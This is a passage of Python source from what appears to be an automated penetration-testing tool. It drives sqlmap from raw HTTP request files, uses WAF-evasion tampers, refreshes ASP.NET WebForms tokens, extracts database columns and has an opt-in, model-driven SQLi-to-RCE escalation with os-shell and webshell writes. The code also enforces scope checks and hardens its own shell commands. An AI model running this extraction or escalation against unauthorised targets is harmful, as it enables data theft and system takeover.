            with open(req_abs, encoding="utf-8") as rf:
                host = re.search(r"(?im)^Host:\s*([^\r\n]+)", rf.read())
            authorized = bool(host) and _scoped_allows(f"https://{host.group(1).strip()}/", _load_allow_file(scope_file))
        except OSError:
            authorized = False
        if not authorized:
            _mark_degraded("sqlmap_rf", "targeted extraction request is outside or missing its authoritative scope; no requests issued")
            return {}
    redirect_flag = "--ignore-redirects " if scope_locked else ""
    MAX_COLS = 20
    if len(columns) > MAX_COLS:
        log("warn", f"Targeted extraction capped at {MAX_COLS} of {len(columns)} columns")
        columns = columns[:MAX_COLS]
    try:
        sch = f'{_quote_pg_ident(schema)}.' if schema else ''
        tq = f'{sch}{_quote_pg_ident(table)}'
    except ValueError as e:
        log("warn", f"Unsafe schema/table identifier — skipping targeted extraction: {e}")
        return {}
    out_rows: dict[str, list[str]] = {}
    for col in columns:
        try:
            cq = _quote_pg_ident(col)
        except ValueError as e:
            log("warn", f"Skipping unsafe column name: {e}")
            continue
        q = f'SELECT {cq} FROM {tq} WHERE {cq} IS NOT NULL LIMIT {int(limit)}'
        cmd = (f'sqlmap -r {_shlex.quote(req_abs)} --batch -v0 --no-cast {redirect_flag}'
               f'--output-dir={_shlex.quote(sqli_dir)} '
               f'--sql-query {_shlex.quote(q)}') + webforms_eval
        _ok, _out = run_cmd(cmd, timeout=900, watch_file=sqli_dir,
                            watch_phase=f"SQLQ-{col}", pty_stdin=True)
        if scope_locked and webforms_eval and (_sqlmap_eval_crashed(_out)
                or "sqlmap_unsafe_eval" in (_out or "").lower()):
            if refresh_errors is not None:
                refresh_errors.append(_out)
            _mark_degraded("sqlmap_rf", "targeted extraction WebForms refresh failed or is unsupported; remaining extraction not tested")
            break
        out_rows[col] = _parse_sqlmap_sql_query_rows(_out)
    return out_rows


# ── NEW: sqlmap via raw request file (--request-file) ───────────────────────────
def _sqlmap_eval_crashed(out: str) -> bool:
    """True if sqlmap's --eval (the WebForms VIEWSTATE/EventValidation refresh) crashed, so
    the run NEVER actually tested the parameter — it must NOT be reported as a clean negative.

    Seen live: a form param value that is a Python-invalid literal (e.g. a leading-zero date
    like 01/01/2020) makes sqlmap's --eval raise 'SyntaxError: invalid decimal literal', sqlmap
    aborts after ~1s, and the wrapper would otherwise log 'complete — no injection confirmed'
    (a silent false-negative). Anti-fabrication: an aborted run is INCONCLUSIVE, not negative.
    """
    return "evaluating provided code" in (out or "").lower()


def _sqlmap_eval_crash_reason(out: str) -> str:
    m = re.search(r"evaluating provided code \('([^']+)'\)", out or "")
    return m.group(1) if m else "eval error"


def run_sqlmap_request_file(req_file: str, domain: str | None = None,
                             level: int = 5, risk: int = 3,
                             extra_flags: str = "",
                             tamper: str = "space2comment,between",
                             lean: bool = False, escalate: bool = False,
                             scope_lock: bool = False) -> bool:
    """
    Run sqlmap against a raw Burp-style HTTP request file.
    Usage: hunt.py --request-file req.txt [--target domain]

    The request file format (Burp Suite export / manual):
        POST /path HTTP/1.1
        Host: target.com
        Content-Type: application/x-www-form-urlencoded
        Cookie: JSESSIONID=abc123

        param1=value1&param2=value2

    sqlmap -r is passed the file directly — it reads method, path, headers,
    cookies, and POST body automatically.
    """
    import re as _re

    if not os.path.isfile(req_file):
        log("err", f"Request file not found: {req_file}")
        return False

    log("phase", f"SQLMAP (request-file): {req_file}")

    # ── Parse request file to extract host/domain for output dir ────────────
    host_from_file = None
    method_from_file = "GET"
    path_from_file = "/"
    has_post_body = False

    try:
        with open(req_file) as fh:
            raw = fh.read()
        lines = raw.split("\n")
        if lines:
            first = lines[0].strip()
            parts = first.split()
            if len(parts) >= 2:
                method_from_file = parts[0].upper()
                path_from_file   = parts[1]
        for ln in lines[1:]:
            if ln.lower().startswith("host:"):
                host_from_file = ln.split(":", 1)[1].strip()
                break
            if not ln.strip() and not has_post_body:
                # blank line = end of headers; body may follow
                has_post_body = (method_from_file in ("POST", "PUT", "PATCH"))
    except Exception as e:
        log("warn", f"Could not parse request file: {e}")

    def _destination(value: str):
        try:
            parsed = urlsplit(value if "://" in value else f"//{value}")
            host = (parsed.hostname or "").lower().rstrip(".")
            return host, parsed.port
        except (TypeError, ValueError):
            return "", None

    request_host, request_port = _destination(host_from_file or "")
    if not request_host or not _is_safe_target(host_from_file or ""):
        log("err", "Request file has no valid Host header; refusing sqlmap execution")
        return False

    if path_from_file.lower().startswith(("http://", "https://")):
        absolute_host, absolute_port = _destination(path_from_file)
        if (absolute_host, absolute_port) != (request_host, request_port):
            log("err", "Absolute request URI and Host header identify different destinations; refusing")
            return False

    if domain:
        allowed_host, allowed_port = _destination(domain)
        port_matches = (
            request_port == allowed_port
            or (allowed_port is None and request_port in (None, 80, 443))
        )
        if request_host != allowed_host or not port_matches:
            log(
                "err",
                f"Request destination {host_from_file!r} does not match authorized target {domain!r}; refusing",
            )
            return False

    effective_domain = domain or host_from_file or "unknown"
    log("info", f"Target: {effective_domain}  {method_from_file} {path_from_file}")
    from scope_checker import _load_allow_file
    from scoped_http import allows as _scoped_allows
    scope_file = os.environ.get("SCOPE_ALLOW_FILE") or os.path.join(_resolve_recon_dir(effective_domain), "scope", "allow.txt")
    persisted_scope = bool(os.environ.get("SCOPE_ALLOW_FILE")) or os.path.exists(scope_file)
    scope_locked = scope_lock or persisted_scope or os.environ.get("SCOPE_LOCK") == "1"
    allowed_hosts = _load_allow_file(scope_file) if persisted_scope else {host_from_file.lower().rstrip(".")}
    if scope_locked and not _scoped_allows(f"https://{host_from_file}/", allowed_hosts):
        _mark_degraded("sqlmap_rf", "request Host is outside or missing its authoritative exact scope; no requests issued")
        return False

    # ── ASP.NET WebForms support (gap fix) ───────────────────────────────────
    # __VIEWSTATE / __EVENTVALIDATION / __VIEWSTATEGENERATOR are server-VALIDATED on
    # every postback; the stale copies in a captured request file are rejected BEFORE
    # the query runs, so sqlmap silently tests nothing and reports a false negative.
    # sqlmap's --eval runs Python before EACH request with the POST params as variables;
    # re-fetch the form URL and reassign all three so every mutated request carries
    # fresh, valid tokens. (Found on a real IIS/WebForms login; tokens here are not
    # session-bound — for ViewStateUserKey-bound apps a cookie-sharing variant is needed.)
    webforms_eval = ""
    _body = ""
    if "\r\n\r\n" in raw:
        _body = raw.split("\r\n\r\n", 1)[1]
    elif "\n\n" in raw:
        _body = raw.split("\n\n", 1)[1]
    # Treat as WebForms only when __VIEWSTATE is an actual POST-BODY param (not a substring
    # in a header/comment), and we know the host.
    if "__VIEWSTATE=" in (_body or "") and host_from_file:
        # Form URL: honour an absolute-form request line; else scheme + host + path
        # (https unless the Host header pins :80).
        if path_from_file.lower().startswith(("http://", "https://")):
            _form_url = path_from_file
        else:
            _scheme = "http" if host_from_file.endswith(":80") else "https"
            _form_url = f"{_scheme}://{host_from_file}{path_from_file}"
        # Forward the captured session cookies so session-bound tokens still validate.
        _cookie_hdr = ""
        for _ln in raw.split("\n"):
            if _ln.lower().startswith("cookie:"):
                _cookie_hdr = _ln.split(":", 1)[1].strip()
                break
        _tok_re = lambda n, html: (lambda m: m.group(1) if m else None)(
            _re.search('"' + n + '"[^>]*value="([^"]*)"', html))
        # PRE-FLIGHT (fail-closed): confirm all three tokens are actually extractable from a
        # fresh fetch. If not, do NOT enable the refresh — a scan with stale/empty tokens
        # would scan rejected postbacks and FALSE-NEGATIVE (the very bug this fixes).
        _wf_ok = False
        _wf_reason = "missing refresh tokens"
        try:
            import requests as _rqf
            try:
                _rqf.packages.urllib3.disable_warnings()
            except Exception:
                pass
            if scope_locked and not _scoped_allows(_form_url, allowed_hosts):
                raise ValueError("scope blocked WebForms form URL")
            _pf_options = {"allow_redirects": False} if scope_locked else {}
            _pf_response = _rqf.get(_form_url, verify=False, timeout=15,
                           headers={"User-Agent": "Mozilla/5.0", "Cookie": _cookie_hdr}, **_pf_options)
            try:
                if scope_locked and _pf_response.status_code in (301, 302, 303, 307, 308):
                    raise ValueError(f"scope blocked WebForms refresh redirect: {_pf_response.headers.get('Location', '')!r}")
                _pf = _pf_response.text
            finally:
                _pf_response.close()
            _wf_ok = all(_tok_re(n, _pf) for n in
                         ("__VIEWSTATE", "__EVENTVALIDATION", "__VIEWSTATEGENERATOR"))
        except Exception as exc:
            _wf_reason = str(exc)
            _wf_ok = False
        if not _wf_ok:
            log("warn", f"ASP.NET WebForms detected but token pre-flight FAILED ({_form_url}) "
                        "— NOT enabling auto-refresh (a stale-token scan would false-negative). "
                        "Verify the form URL / session binding manually.")
            if scope_locked:
                _mark_degraded("sqlmap_rf", f"WebForms token preflight failed: {_wf_reason}; no stale-token SQLi scan issued")
                _brain_phase_complete("SQLMAP-RF", False, detail=f"target={effective_domain} WebForms refresh unavailable")
                return False
        else:
            # json.dumps makes the URL + cookie SAFE Python string literals — a quote/backslash
            # in the request-file path can no longer break out and execute code in sqlmap's
            # --eval on the OPERATOR BOX (codex+grok: critical RCE in the first cut). Stdlib
            # urllib so the eval runs even where sqlmap's python lacks `requests`.
            _refresh_fetch = "_vsT=_U.urlopen(_rq,timeout=15,context=_cx).read().decode('utf-8','replace'); "
            if scope_locked:
                # Standard library only: sqlmap may use an interpreter without
                # requests or repo imports. Reject ALL refresh redirects before
                # urllib can contact their destinations (including same-host).
                _refresh_fetch = (
                    "_NR=type('_NoRedirect',(_U.HTTPRedirectHandler,),{'redirect_request':lambda *a,**k:None}); "
                    "_op=_U.build_opener(_U.HTTPSHandler(context=_cx),_NR()); "
                    "_rp=_op.open(_rq,timeout=15); _vsT=_rp.read(300000).decode('utf-8','replace'); _rp.close(); "
                )
            _assign_tokens = (
                "__VIEWSTATE=_g('__VIEWSTATE') or __VIEWSTATE; "
                "__EVENTVALIDATION=_g('__EVENTVALIDATION') or __EVENTVALIDATION; "
                "__VIEWSTATEGENERATOR=_g('__VIEWSTATEGENERATOR') or __VIEWSTATEGENERATOR"
            )
            if scope_locked:
                _assign_tokens = (
                    "__VIEWSTATE=_g('__VIEWSTATE'); __EVENTVALIDATION=_g('__EVENTVALIDATION'); "
                    "__VIEWSTATEGENERATOR=_g('__VIEWSTATEGENERATOR'); "
                    "assert __VIEWSTATE and __EVENTVALIDATION and __VIEWSTATEGENERATOR, 'WebForms refresh missing tokens'"
                )
            _ec = (
                "import urllib.request as _U,re as _R,ssl as _SS; "
                "_cx=_SS.create_default_context(); _cx.check_hostname=False; _cx.verify_mode=_SS.CERT_NONE; "
                f"_rq=_U.Request({json.dumps(_form_url)},headers={{'User-Agent':'Mozilla/5.0','Cookie':{json.dumps(_cookie_hdr)}}}); "
                + _refresh_fetch +
                "_g=lambda n:(lambda m:m.group(1) if m else None)(_R.search('\"'+n+'\"[^>]*value=\"([^\"]*)\"',_vsT)); "
            ) + _assign_tokens
            import shlex as _shlex0
            webforms_eval = " --eval=" + _shlex0.quote(_ec)
            log("ok", f"ASP.NET WebForms detected ({_form_url}) — auto-refreshing "
                      "VIEWSTATE/EventValidation per request (token pre-flight OK)")

    if not _which("sqlmap"):
        log("warn", "sqlmap not installed — brew install sqlmap")
        return False

    # ── Output directory ─────────────────────────────────────────────────────
    findings_dir = _resolve_findings_dir(effective_domain, create=True)
    sqli_dir     = os.path.join(findings_dir, "sqlmap_reqfile")
    os.makedirs(sqli_dir, exist_ok=True)

    sqli_out  = os.path.join(sqli_dir, "results.txt")
    req_abs   = os.path.abspath(req_file)

    # ── Build sqlmap command ─────────────────────────────────────────────────
    # -r  : read from raw request file (handles method, headers, body)
    # --batch: non-interactive  |  --level 5 / --risk 3: maximum coverage
    # --dbs --tables: enumerate on injection  |  --random-agent: rotate UA
    # --tamper: WAF-evasion (configurable via `tamper`; "" disables — see retry below)
    # lean mode: omit --dbs --tables so a targeted --sql-query/--dump makes only the few
    # requests it needs (heavy re-enumeration every call is what trips edge rate-limiting /
    # 421 Misdirected Request storms on protected targets).
    enum_clause = '' if lean else '--dbs --tables '
    # Shell-injection hardening: this string runs via /bin/sh -c, and req_abs / sqli_dir / sqli_out
    # derive from the request-file path and its (attacker-controllable) Host header, while `tamper`
    # comes from --sqlmap-tamper. shlex.quote every interpolated value (the sibling
    # _sqlmap_targeted_extract already does). extra_flags/extra stay operator-supplied (raw flags).
    import shlex as _shlex
    _q_req, _q_dir, _q_out = _shlex.quote(req_abs), _shlex.quote(sqli_dir), _shlex.quote(sqli_out)
    # extra_flags is operator-supplied (--sqlmap-extra); `extra` is hard-coded.
    # Tokenize + re-quote each flag so the latent sink can never become a shell
    # injection regardless of future callers (e.g. if brain/LLM/scanner output
    # is ever wired into extra_flags). shlex.split preserves distinct argv
    # tokens (--dump, -D, --sql-query …); shlex.quote defangs metacharacters.
    def _quote_flags(*raw: str) -> str:
        toks = []
        for r in raw:
            toks.extend(_shlex.split(r or ""))
        return " ".join(_shlex.quote(t) for t in toks)
    def _build(tamper_clause: str, extra: str = "") -> str:
        redirect_flag = '--ignore-redirects ' if scope_locked else ''
        return (
            f'sqlmap -r {_q_req} '
            f'--batch --level={level} --risk={risk} '
            f'{enum_clause}--random-agent {tamper_clause}'
            f'--output-dir={_q_dir} --results-file={_q_out} '
            f'--timeout=15 --retries=2 {redirect_flag}'
            f'{_quote_flags(extra_flags, extra)}'
        ).strip()

    tamper_clause = f'--tamper={_shlex.quote(tamper)} ' if tamper else ''
    cmd = _build(tamper_clause) + webforms_eval

    log("info", f"Running: {cmd}")
    # pty_stdin=True is REQUIRED here: sqlmap's `-r` (request-file) mode silently
    # falls into "using 'STDIN' for parsing targets list" — testing NOTHING — when
    # stdin is not a tty (nohup, cron, agent.py, any subprocess). sqlmap's
    # _setStdinPipeTargets() only early-returns on conf.url, never conf.requestFile.
    # A pty on the child's fd 0 makes os.isatty(0) True so `-r` is honoured.
    ok, out = run_cmd(cmd, timeout=2400, watch_file=sqli_dir, watch_phase="SQLMAP-RF",
                      pty_stdin=True)
    print(out[-4000:] if len(out) > 4000 else out)
    def _refresh_failed(output: str) -> bool:
        return scope_locked and bool(webforms_eval) and (_sqlmap_eval_crashed(output)
               or "sqlmap_unsafe_eval" in (output or "").lower())
    refresh_failed = _refresh_failed(out)

    # ── Auto-retry a BLANK dump WITHOUT tampers ──────────────────────────────
    # space2comment/between are great for getting injection *detected* through a
    # WAF, but they can mangle the heavier data-EXTRACTION payloads — observed on
    # target.example.invalid: 488 HTTP 500s and every dumped cell `<blank>`, while a
    # tamper-less re-dump returned real rows instantly. So when the operator asked
    # for a dump and it came back all-`<blank>`, re-fetch fresh and tamper-less so
    # request-file mode produces actual PoC data, not just a detection.
    dump_requested = "--dump" in (extra_flags or "")
    if not refresh_failed and dump_requested and tamper and _sqlmap_dump_failed(out):
        log("warn", "Dump extraction failed with tampers active (blank/errored) — "
                    "retrying WITHOUT tampers (--fresh-queries); tampers can corrupt "
                    "the heavier data-extraction payloads")
        cmd2 = _build('', '--fresh-queries') + webforms_eval
        log("info", f"Running: {cmd2}")
        ok2, out2 = run_cmd(cmd2, timeout=2400, watch_file=sqli_dir,
                            watch_phase="SQLMAP-RF-NOTAMPER", pty_stdin=True)
        print(out2[-4000:] if len(out2) > 4000 else out2)
        # Adopt the retry ONLY if it actually extracted real rows; otherwise keep
        # run 1 so a flaky/worse retry never discards data. (run 1 extracted nothing
        # to get here, so adopting a retry that DID is strictly an improvement.)
        if _refresh_failed(out2):
            # Do not hide a token-refresh abort behind the first run's output
            # or proceed to a stale-token extraction fallback.
            refresh_failed = True
            ok, out = False, out2
        elif _sqlmap_has_real_dump_rows(out2):
            ok, out = ok2, out2
        else:
            log("warn", "Tamper-less retry produced no data either — keeping original output")

    # ── Targeted per-column fallback (reflection-limited endpoints) ──────────
    # If a dump still failed (e.g. a wide table whose full rows overflow a limited
    # UNION reflection — the target's GetSearch autocomplete), fall back to fetching
    # each requested -C column as ONE short --sql-query expression. This recovered
    # the citizen IdProof/IdProofType values where the full --dump returned nothing.
    if not refresh_failed and dump_requested and _sqlmap_dump_failed(out):
        _schema, _table, _cols, _limit = _extract_dump_targets(extra_flags)
        if _table and _cols:
            log("warn", f"Full dump failed — targeted per-column --sql-query extraction "
                        f"on {_table} ({len(_cols)} col(s)); reflection-limited endpoint")
            extraction_refresh_errors: list[str] = []
            extract_options = {"scope_lock": True, "webforms_eval": webforms_eval,
                               "refresh_errors": extraction_refresh_errors} if scope_locked else {}
            extracted = _sqlmap_targeted_extract(req_abs, sqli_dir, _schema, _table, _cols, _limit, **extract_options)
            if extraction_refresh_errors:
                refresh_failed = True
                ok, out = False, extraction_refresh_errors[-1]
            nrows = sum(len(v) for v in extracted.values())
            if nrows:
                poc_f = os.path.join(sqli_dir, "TARGETED_EXTRACT.txt")
                try:
                    with open(poc_f, "w") as pf:
                        pf.write(f"Target:  {effective_domain}\nTable:   {_schema+'.' if _schema else ''}{_table}\n\n")
                        for c, vals in extracted.items():
                            pf.write(f"== {_table}.{c} ({len(vals)} row(s)) ==\n" + "\n".join(vals) + "\n\n")
                    log("crit", f"Targeted extraction recovered {nrows} value(s) → {poc_f}")
                except OSError as e:
                    # Don't lose recovered data to a file-write failure (e.g. macOS TCC lock).
                    log("crit", f"Targeted extraction recovered {nrows} value(s) "
                                f"(could not write {poc_f}: {e})")
            else:
                log("warn", "Targeted per-column extraction also returned nothing")
        elif _table and not _cols:
            log("info", f"Dump failed on a reflection-limited endpoint — add "
                        f"-C col1,col2 to {_table} for targeted per-column PoC extraction")

    # ── Parse results: robust CONFIRMED-injection detection ──────────────────
    conf = _parse_sqlmap_confirmation(out)
    if refresh_failed:
        ok = False
        conf["confirmed"] = False
        _mark_degraded("sqlmap_rf", "WebForms token refresh failed or --eval is unsupported; request-file SQLi coverage is INCONCLUSIVE")
    # results.txt CSV is an extra signal on a fresh (non-resumed) run.
    if os.path.isfile(sqli_out) and not refresh_failed:
        # audit-fix (finding 10): context-managed read (was a leaked fd).
        with open(sqli_out) as _sf:
            for ln in _sf:
                low_ln = ln.lower()
                # ANTI-FABRICATION: "injection point" also matches "false positive or
                # unexploitable injection point detected"; "injectable" matches "not
                # injectable". Only a POSITIVE row may confirm — exclude the rejections.
                if (("injectable" in low_ln or "injection point" in low_ln)
                        and "false positive" not in low_ln and "unexploitable" not in low_ln
                        and "not injectable" not in low_ln and "does not seem" not in low_ln
                        and "do not appear" not in low_ln):
                    conf["confirmed"] = True

    target_url = path_from_file if path_from_file.lower().startswith("http") \
        else f"https://{effective_domain}{path_from_file}"

    if conf["confirmed"]:
        log("crit", f"INJECTABLE: {effective_domain} {method_from_file} {path_from_file}")
        if conf["dbms"]:
            log("crit", f"  ↳ DBMS: {conf['dbms']}")
        if conf["types"]:
            log("crit", f"  ↳ Technique(s): {', '.join(conf['types'])}")
        if conf["params"]:
            log("crit", f"  ↳ Parameter(s): {', '.join(conf['params'])}")
        if conf["tables"]:
            shown = ", ".join(conf["tables"][:8])
            more = f" (+{len(conf['tables']) - 8} more)" if len(conf["tables"]) > 8 else ""
            log("crit", f"  ↳ {len(conf['tables'])} table(s): {shown}{more}")
        summary_f = os.path.join(sqli_dir, "INJECTABLE_PARAMS.txt")
        with open(summary_f, "w") as sf:
            sf.write(f"Target:    {effective_domain}\n")
            sf.write(f"URL:       {target_url}\n")
            sf.write(f"Method:    {method_from_file}\n")
            sf.write(f"Request:   {req_abs}\n")
            sf.write(f"DBMS:      {conf['dbms'] or 'unknown'}\n")
            sf.write(f"Technique: {', '.join(conf['types']) or 'n/a'}\n")
            sf.write(f"Param(s):  {', '.join(conf['params']) or 'n/a'}\n\n")
            if conf["payloads"]:
                sf.write("PAYLOADS:\n" + "\n".join(conf["payloads"]) + "\n\n")
            if conf["tables"]:
                sf.write(f"ENUMERATED TABLES ({len(conf['tables'])}):\n"
                         + "\n".join(conf["tables"]) + "\n")
        log("crit", f"Summary → {summary_f}")
    elif _sqlmap_eval_crashed(out) or refresh_failed:
        # The --eval (WebForms token refresh) crashed → the parameter was NEVER tested.
        # Report INCONCLUSIVE, not a clean negative (anti-fabrication / false-negative guard).
        log("warn", f"sqlmap (request-file) INCONCLUSIVE — the WebForms --eval token refresh "
                    f"CRASHED ({_sqlmap_eval_crash_reason(out)}); the scan did NOT actually test "
                    f"the parameter, so this is NOT a clean negative. Re-test (e.g. avoid a "
                    f"Python-invalid param value such as a leading-zero date like 01/01/2020). → {sqli_dir}")
        try:
            _mark_degraded("sqlmap_rf", "WebForms --eval crashed; request-file SQLi coverage is "
                           "UNRELIABLE for this target — do NOT read 'no injection' as a clean result")
        except Exception:
            pass
    else:
        log("ok", f"sqlmap (request-file) complete — no injection confirmed → {sqli_dir}")

    # End-of-phase narration (honest assessment only — does NOT escalate).
    if _brain and _brain.enabled:
        _brain_phase_complete(
            "SQLMAP-RF",
            ok,
            detail=(f"target={effective_domain} method={method_from_file} "
                    f"path={path_from_file} confirmed={conf['confirmed']} "
                    f"dbms={conf['dbms'] or 'n/a'} techniques={';'.join(conf['types']) or 'n/a'}"),
            artifacts={"sqlmap_reqfile": sqli_dir},
        )

    # ── SQLi→RCE escalation ──────────────────────────────────────────────────
    # Hand the CONFIRMED injection to the active exploit loop (run_command-driven)
    # so the brain demonstrates real impact (PostgreSQL stacked queries -> COPY ...
    # TO PROGRAM / --os-shell). This is the path that actually exercises run_command;
    # the narration hook above only assesses. brain.run_command auto-allocates a pty
    # for any `sqlmap -r` it issues, so the escalation's sqlmap calls don't re-hit
    # the non-tty STDIN bug.
    # OPT-IN ONLY: this loop runs MODEL-GENERATED sqlmap including --os-shell and
    # --file-write (webshell) against the LIVE target. Off by default so a confirmation
    # run never autonomously attempts RCE/file-write on production (the model also emits
    # wrong DB names / empty responses). Enable deliberately with --sqli-rce.
    if scope_locked and escalate and conf["confirmed"]:
        _mark_degraded("sqlmap_rf", "model-driven SQLi escalation disabled under exact scope: generated commands have no enforced network boundary")
    elif escalate and conf["confirmed"] and _brain and _brain.enabled:
        evidence = _sqlmap_evidence_block(conf)
        extra = _sqli_rce_hints(conf, req_abs, target_url)
        log("phase", f"SQLi→RCE escalation (brain exploit loop) → {target_url}")
        try:
            _brain.exploit_finding(target_url, "SQL Injection", evidence,
                                   findings_dir=findings_dir, extra_context=extra)
        except Exception as e:
            log("warn", f"brain exploit loop error: {e}")
    elif conf["confirmed"]:
        log("info", "SQLi confirmed — autonomous SQLi→RCE escalation NOT run "
                    "(opt-in via --sqli-rce; it issues model-generated os-shell/file-write "
                    "against the live target).")

    return bool(conf["confirmed"])


# ── POST-aware katana crawl + arjun POST param discovery ────────────────────────
def run_post_param_discovery(domain: str,
                              cookies: str = "",
                              headers: dict | None = None,
                              session_file: str = "",
                              auto_install_lp: bool = True,
                              scope_lock: bool = False,
                              exact_hosts=None,
                              allow_file: str | None = None) -> bool:
    """
    Discover POST endpoints and their parameters — the gap that gau/wayback miss.

    Priority tool chain:
    1. lightpanda fetch (JS-rendered HTML) → parse all <form> elements with real input names
       Falls back to plain HTTP GET if lightpanda not installed (auto-install attempted).
    2. arjun -m POST on bounded candidates → brute-forces hidden POST param names
    3. Writes post_params.json + post_urls.txt to recon/params/
    4. sqlmap --data on each POST endpoint with discovered params

    Why lightpanda > katana for forms:
    - Executes JavaScript before dumping HTML → catches dynamically-injected forms (JSP, React)
    - Sees forms that require JS to render (single-page apps, Spring MVC, etc.)
    - katana -form-extraction is passive/shallow and misses JS-rendered forms entirely

    Hidden-parameter probing uses the bundled small wordlist with serial pacing
    and a default five-URL cap (ARJUN_POST_MAX_URLS=0 removes that cap). Passive
    form extraction keeps its separate page budget and successful form evidence.
    """
    import json as _json
    import urllib.parse

    log("phase", f"POST PARAM DISCOVERY: {domain}")
    recon_dir  = _resolve_recon_dir(domain)
    params_dir = os.path.join(recon_dir, "params")
    os.makedirs(params_dir, exist_ok=True)
    allowed_hosts = _exact_allowed_hosts(domain, recon_dir)
    from scope_checker import _load_allow_file
    from scoped_http import allows as _scoped_allows

    scope_file = allow_file or os.environ.get("SCOPE_ALLOW_FILE") or os.path.join(recon_dir, "scope", "allow.txt")
    persisted_scope = allow_file is not None or bool(os.environ.get("SCOPE_ALLOW_FILE")) or os.path.exists(scope_file)
    scope_locked = scope_lock or exact_hosts is not None or persisted_scope or os.environ.get("SCOPE_LOCK") == "1"
    if persisted_scope:
        transport_hosts = _load_allow_file(scope_file)
    elif exact_hosts is not None:
        transport_hosts = set(exact_hosts)
    else:
        target = urlsplit(domain if "://" in domain else f"https://{domain}")
        transport_hosts = {target.netloc} if target.netloc else set()
    if scope_locked and not transport_hosts:
        _mark_degraded("post_params", "missing or empty exact-host form discovery allowlist; no requests issued")
        return False

    def _discovery_url_allowed(url: str) -> bool:
        return (_scoped_allows(url, transport_hosts) if scope_locked
                else _url_in_exact_allowed_hosts(url, allowed_hosts))

    if _brain and _brain.enabled:
        _brain.phase_start("POST-PARAMS", f"target={domain}")

    # ── Resolve live hosts ────────────────────────────────────────────────────
    live_file = os.path.join(recon_dir, "live", "urls.txt")
    legacy_live_file = os.path.join(recon_dir, "urls", "live_hosts.txt")
    if not os.path.isfile(live_file):
        live_file = legacy_live_file

    def _looks_form_page(url: str, *, known_html: bool = False) -> bool:
        parsed = urlsplit(url)
        lower = url.lower()
        path = (parsed.path or "").lower()
        static_suffixes = (
            ".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
            ".woff", ".woff2", ".ttf", ".eot", ".pdf", ".zip", ".gz",
            ".tar", ".tgz", ".mp4", ".webm", ".json", ".xml",
        )
        if path.endswith(static_suffixes):
            return False
        return (
            known_html or path == "" or lower.endswith("/")
            or any(token in lower for token in (
                ".jsp", ".jspx", ".php", ".asp", ".aspx", ".do", ".action", ".html", ".htm",
            ))
        )

    def _seed_score(url: str, source_tag: str) -> tuple[int, int]:
        lower = url.lower()
        score = 0
        if source_tag == "live":
            score += 40
        elif source_tag == "top":
            score += 30
        elif source_tag == "gau":
            score += 20
        elif source_tag == "wayback":
            score += 15
        elif source_tag == "all":
            score += 10

        if lower.startswith("https://"):
            score += 3
        if "?" in lower:
            score += 2

        high_signal_tokens = (
            "dispatch", "abstract", "report", "form", "entry", "search",
            "login", "submit", "save", "create", "update", "edit", "export",
            "rice", "scm", "dist", "district",
        )
        score += sum(4 for token in high_signal_tokens if token in lower)
        return (-score, len(url))

    seed_candidates: list[tuple[str, str]] = []
    seen_seeds: set[str] = set()
    from discovery_feedback import normalize_url
    for source_file in (
        ("live", live_file),
        ("top", os.path.join(params_dir, "top_urls.txt")),
        ("discovery", os.path.join(recon_dir, "urls", "discovered_html.txt")),
        ("gau", os.path.join(recon_dir, "urls", "gau.txt")),
        ("wayback", os.path.join(recon_dir, "urls", "waybackurls.txt")),
        ("all", os.path.join(recon_dir, "urls", "all.txt")),
    ):
        source_tag, source_path = source_file
        candidates = _collect_urls_from_file(source_path, limit=251)
        if len(candidates) > 250:
            _mark_degraded("post_params", f"form input source capped at 250 URLs: {source_tag}")
        for url in candidates[:250]:
            if not _discovery_url_allowed(url):
                continue
            # Discovery's HTML list is MIME-qualified; guessing from its suffix
            # would discard valid extensionless application pages such as /contact.
            if not _looks_form_page(url, known_html=source_tag == "discovery"):
                continue
            key = normalize_url(url)
            if key is None or key in seen_seeds:
                continue
            seen_seeds.add(key)
            seed_candidates.append((url, source_tag))

    if len(seed_candidates) > 30:
        _mark_degraded("post_params", f"HTML page surface capped: reading 30 of {len(seed_candidates)} pages")
    seed_urls = [
        url for url, _ in sorted(
            seed_candidates,
            key=lambda item: _seed_score(item[0], item[1])
        )[:30]
    ]

    if not seed_urls:
        log("warn", "No live or historical HTML pages for POST discovery")
        return False

    post_urls:   list[str] = []
    post_params: dict      = {}   # url → {method: str, params: [str], inputs: [str]}
    forms_raw:   list[dict] = []  # raw parsed forms for logging

    # ── Try to auto-install lightpanda if missing ────────────────────────────
    lp = None if scope_locked else _lightpanda_bin()
    if not scope_locked and not lp and auto_install_lp:
        log("info", "lightpanda not found — attempting auto-install...")
        if _install_lightpanda():
            lp = _lightpanda_bin()

    if scope_locked:
        _mark_degraded("post_params", "exact scope: static HTTP forms only; Lightpanda JavaScript rendering unavailable without enforced request containment")
        log("info", f"scoped HTTP: reading {min(len(seed_urls), 30)} pages for static form extraction")
    elif lp:
        log("info", f"lightpanda: JS-rendering {min(len(seed_urls), 30)} pages for form extraction")
    else:
        log("warn", "lightpanda unavailable — falling back to plain HTTP form parse (no JS rendering)")

    # ── Step 1: lightpanda form extraction (preferred) ───────────────────────
    lp_forms_file = os.path.join(params_dir, "lightpanda_forms.json")
    all_forms: list[dict] = []   # {page_url, action, method, inputs}
    rejected_form_actions = 0
    fetch_errors: list[dict] = []

    for host in seed_urls[:30]:
        fetch_options = {"exact_hosts": transport_hosts, "errors": fetch_errors} if scope_locked else {}
        forms = _lightpanda_fetch_forms(host, cookies=cookies, headers=headers, timeout=20, **fetch_options)
        for form in forms:
            action = form.get("action", "")
            method = form.get("method", "GET").upper()
            inputs = form.get("inputs", [])

            # Resolve every action against the page, then exact-scope it.  HTML
            # is target-controlled and may point at an unrelated third party.
            action = urllib.parse.urljoin(host, action) if action else host
            action_allowed = _discovery_url_allowed(action)
            if not action_allowed:
                rejected_form_actions += 1

            entry = {
                "page_url": host,
                "action":   action,
                "method":   method,
                "inputs":   inputs,
                "scope_allowed": action_allowed,
            }
            all_forms.append(entry)

            if action_allowed and method == "POST" and inputs:
                post_urls.append(action)
                if action not in post_params:
                    post_params[action] = {"method": "POST", "params": inputs, "inputs": inputs}
                else:
                    # merge input names
                    existing = post_params[action]["params"]
                    post_params[action]["params"] = list(dict.fromkeys(existing + inputs))

    # Save all forms (GET + POST) for reference
    with open(lp_forms_file, "w") as ff:
        _json.dump(all_forms, ff, indent=2)
    if fetch_errors:
        with open(os.path.join(params_dir, "form_fetch_errors.json"), "w") as ef:
            _json.dump(fetch_errors, ef, indent=2)

    total_forms = len(all_forms)
